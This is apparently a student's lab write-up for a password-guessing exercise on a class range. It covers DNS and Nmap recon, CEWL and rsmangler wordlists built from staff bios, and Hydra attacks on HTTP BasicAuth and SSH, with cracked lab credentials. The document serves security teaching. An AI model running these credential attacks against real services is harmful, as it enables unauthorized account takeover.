

# Lab 5.1 — Password-Guessing (Kali → Shire 10.0.5.21)

**Course:** Sec-335 / Password Guessing
**Student:** Cameron Jalbert

---

## Summary

Goal: perform **informed password guessing** (not raw brute force) against services on `10.0.5.21` by:

* Enumerating the hostname (DNS).
* Crawling biography pages with **CEWL** to make **user-specific wordlists**.
* **Mangling** those lists with **rsmangler** (length-bounded).
* Mapping services with **Nmap** and content with **dirb**.
* Testing credentials with **Hydra** against **HTTP BasicAuth** and **SSH**.

> ⚠️ Lab ethics: All activity is against a **controlled class range**. Don’t run these techniques against systems you don’t own or have explicit permission to test.

---

## Environment

* Attacker: **Kali** (hydra, cewl, rsmangler, dirb, nmap)
* Target: **10.0.5.21** (web + ssh)
* Shire DNS: **10.0.5.22**

Directory layout on Kali for this lab:

```
~/targets/10.0.5.21/
  ├─ wordlists/
     ├─ frodo.txt, pippin.txt, bilbo.txt, samwise.txt
     ├─ frodo_parse.txt, ...
     ├─ frodo_mangled.txt, ...
```

---

## Deliverable 1 — NSLookup (reverse DNS)

**Command (force TCP to the Shire DNS):**

```bash
nslookup -vc 10.0.5.21 10.0.5.22
```

**Result:** `bios.shire.org`

![Deliverable 1 — nslookup](https://github.com/user-attachments/assets/05813e48-9525-4051-9a12-67c66d1eca37)

> `-vc` = use TCP (“virtual circuit”). The final arg `10.0.5.22` tells `nslookup` to ask the **Shire** DNS instead of your default resolver.

---

## CEWL — Custom wordlists per staff page

We build **focused** lists (proper nouns, names, places) from **each** bio:

```bash
# minimum length 5; include counts (-c) to dedupe later if wanted
cewl -c -m 5 http://10.0.5.21/bios/frodo   -w frodo.txt
cewl -c -m 5 http://10.0.5.21/bios/samwise -w samwise.txt
cewl -c -m 5 http://10.0.5.21/bios/bilbo   -w bilbo.txt
cewl -c -m 5 http://10.0.5.21/bios/pippin  -w pippin.txt
```

![CEWL runs](https://github.com/user-attachments/assets/29effde7-8a87-484f-9d33-1a9c431b025d)

**Tips**

* Use `-m <len>` to drop short junk words.
* CEWL pulls a lot—**curate** down to proper-noun candidates (names, places, titles).
* If deduping, `sort -u` works well; keep case for later mangling.

---

## rsmangler — Length-bounded variants (9–12)

Target lengths are **9–12** to keep lists realistic and reduce runtime.

```bash
# Example; repeat for each user list
rsmangler -f frodo.txt  --min 9 --max 12 -o frodo_mangled.txt
rsmangler -f samwise.txt --min 9 --max 12 -o samwise_mangled.txt
rsmangler -f bilbo.txt  --min 9 --max 12 -o bilbo_mangled.txt
rsmangler -f pippin.txt --min 9 --max 12 -o pippin_mangled.txt

# sanity check counts (aim < ~1,500 each)
wc -l *_mangled.txt
```

![rsmangler preview](https://github.com/user-attachments/assets/e4369ea5-7aa9-4bcc-bddb-b0cef2a58082)

**Notes / constraints:**
Classmates hit **OOM** (out-of-memory) with giant lists. Bound by `--min/--max`, keep sources small (4–5 best words), and prune early. This is Due to low resources on our virtual machines, trying to make giant wordlists. The Zsh shell will time out due to administrator rules set on our machines, halting in-depth wordlists. 

---

## Deliverable 2 — Nmap service enumeration

```bash
sudo nmap -sV -p- 10.0.5.21
```

**Observed:**

* `22/tcp open  ssh      OpenSSH 8.0 (protocol 2.0)`
* `80/tcp open  http     Apache httpd 2.4.37 ((rocky))`
* `9090/tcp closed zeus-admin`
* ~65k filtered

![Deliverable 2 — nmap](https://github.com/user-attachments/assets/dfe763db-7199-4b4c-8b2d-24cc8a7192b5)


---

## Deliverable 3 — dirb (no recursion)

```bash
dirb http://10.0.5.21 -r
```

Findings included:

* `/admin` → **401/403** challenge
* `/bios/`, `/categories/`, `/images/`, `/cgi-bin/`, `/index.html`, `/sitemap.xml`, `/tags/`

![Deliverable 3 — dirb](https://github.com/user-attachments/assets/e9f0f71c-c898-460c-add0-d4da4a7ee43e)

---

## Deliverable 4 — HTTP BasicAuth prompt (/admin/)

Visiting `/admin/` prompts for **HTTP BasicAuth** (browser-level popup; *not* a form post):

![Deliverable 4 — basic auth prompt](https://github.com/user-attachments/assets/e2e100d2-fb88-4f47-86ee-06e12395cdbd)

> Why this matters: choose the correct Hydra module (**`http-get`** for BasicAuth) instead of `http-post-form` (HTML form logins).

---

## Deliverable 5 — Crack 3× HTTP BasicAuth logins with Hydra

**Important:** **Always** include the **trailing slash** `/admin/`. Without it, Hydra may show **false positives**.

```bash
# pattern: single-user attack against BasicAuth on /admin/
hydra -l frodo -p frodo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l bilbo -p bilbo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
# (repeat for other users, e.g., samwise, pippin)
```

My hits (examples from screenshots):

 `frodo : 1Brandywine`
* ![Hydra HTTP — frodo](https://github.com/user-attachments/assets/3875df24-5163-4d14-8b72-164f0353d818)

 `pippin : adminPippin`
* ![Hydra HTTP — pippin](https://github.com/user-attachments/assets/49983872-bf8e-42c7-9da4-b51f55e09d9b)

 `bilbo : Rivendell107`
* ![Hydra HTTP - bilbo](https://github.com/user-attachments/assets/5501b37d-e81e-4b28-bad4-c8efec819c3a)
---
Validate by logging in via browser to `/admin/`:

![Admin welcome](https://github.com/user-attachments/assets/2d31fa85-d135-4c73-8fec-31edb6f6e554)

**Tuning:**
Use `-f` to stop on first hit; expand to `-L`/`-P` lists for multi-user runs if needed. Keep lists compact (see rsmangler section).

---

## Deliverable 6 — Crack 3× SSH logins with Hydra

SSH accounts use **`first.lastname`** (no nickname “pippin”; use **`peregrin.took`**).

```bash
# tune parallelism down a bit for SSH
hydra -l bilbo.baggins -P bilbo_mangled.txt -s 22 -f 10.0.5.21 ssh -t 4
# repeat for others: frodo.baggins, samwise.gamgee, peregrin.took
```

Example hit:

* `bilbo.baggins : Frodo2013`

![Hydra SSH — bilbo.baggins](https://github.com/user-attachments/assets/c8789b8f-3596-4057-947b-e08ddcca7a35)

**Why `-t 4`?**
SSH tears down quickly on failure; too many concurrent tasks slows progress due to backoff/locks.(I didn't for the sake of time)

---

## What I Actually Ran (command log)

```bash
# DNS
nslookup -vc 10.0.5.21 10.0.5.22

# CEWL (per-bio)
cewl -c -m 5 http://10.0.5.21/bios/frodo   -w frodo.txt
cewl -c -m 5 http://10.0.5.21/bios/samwise -w samwise.txt
cewl -c -m 5 http://10.0.5.21/bios/bilbo   -w bilbo.txt
cewl -c -m 5 http://10.0.5.21/bios/pippin  -w pippin.txt

# rsmangler (bounded length 9–12)
rsmangler -f frodo_parse.txt   --min 9 --max 12 -o frodo_mangled.txt
rsmangler -f samwise_parse.txt --min 9 --max 12 -o samwise_mangled.txt
rsmangler -f bilbo_parse.txt   --min 9 --max 12 -o bilbo_mangled.txt
rsmangler -f pippin_parse.txt  --min 9 --max 12 -o pippin_mangled.txt


# Recon
sudo nmap -sV -p- 10.0.5.21
dirb http://10.0.5.21 -r

# Hydra (HTTP BasicAuth)
hydra -l frodo -p frodo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/
hydra -l bilbo -p bilbo_mangled.txt -s 80 -f 10.0.5.21 http-get /admin/

# Hydra (SSH)
hydra -l bilbo.baggins -P bilbo_mangled.txt -s 22 -f 10.0.5.21 ssh -t 4
```

---

## Journal (Deliverable 7)

### CEWL notes

* `-m <len>` filters short words (reduced noise).
* Use **one list per person**—bios produce different proper nouns.
* Post-processing: keep **names/titles/places**; drop fillers (“the”, “and”, etc.).

### rsmangler notes

* Use **`--min 9 --max 12`** to keep lists tight and realistic.
* Start with **4–5 best words** per user (avoid OOM).
* `wc -l` to sanity-check size; stay under ~1,500 lines.
* If lists balloon, split or prune before mangling.

### Hydra / modules

* `/admin/` uses **HTTP BasicAuth** → module: `http-get` (not `http-post-form`).
* **Trailing slash is mandatory** with Hydra to avoid false positives (`/admin/` vs `/admin`).
* Use `-f` to stop on first valid pair; adjust `-t` low for SSH (e.g., 4).

### Issues & fixes

* **Hydra false positives** → fixed by adding trailing slash and using correct module.
* **rsmangler big memory use** → reduced inputs + strict min/max length.
* **SSH throttling** → reduced tasks (`-t 4`) and kept lists small.

---

## Rubric Mapping (quick checklist)

* [x] **Deliverable 1** — DNS hostname screenshot (`nslookup`)
* [x] **Deliverable 2** — Nmap scan & versions screenshot
* [x] **Deliverable 3** — `dirb -r` screenshot with discovered dirs
* [x] **Deliverable 4** — Browser prompt screenshot for `/admin/`
* [x] **Deliverable 5** — ≥3 HTTP BasicAuth creds (Hydra outputs + validated)
* [x] **Deliverable 6** — ≥3 SSH creds (Hydra outputs)
* [x] **Deliverable 7** — Journal page (notes above)

---

## Appendix — Alternate/Helpful Commands

* Spider all bios (depth 1):

  ```bash
  cewl -d 1 http://10.0.5.21/bios -w bios.txt
  ```
* Filter to capitalized words (names) only:

  ```bash
  grep '^[A-Z]' bios.txt | sort -u > bios_caps.txt
  ```
* Combine lists then unique:

  ```bash
  sort -u bilbo.txt frodo.txt pippin.txt samwise.txt > combined.txt
  ```

---


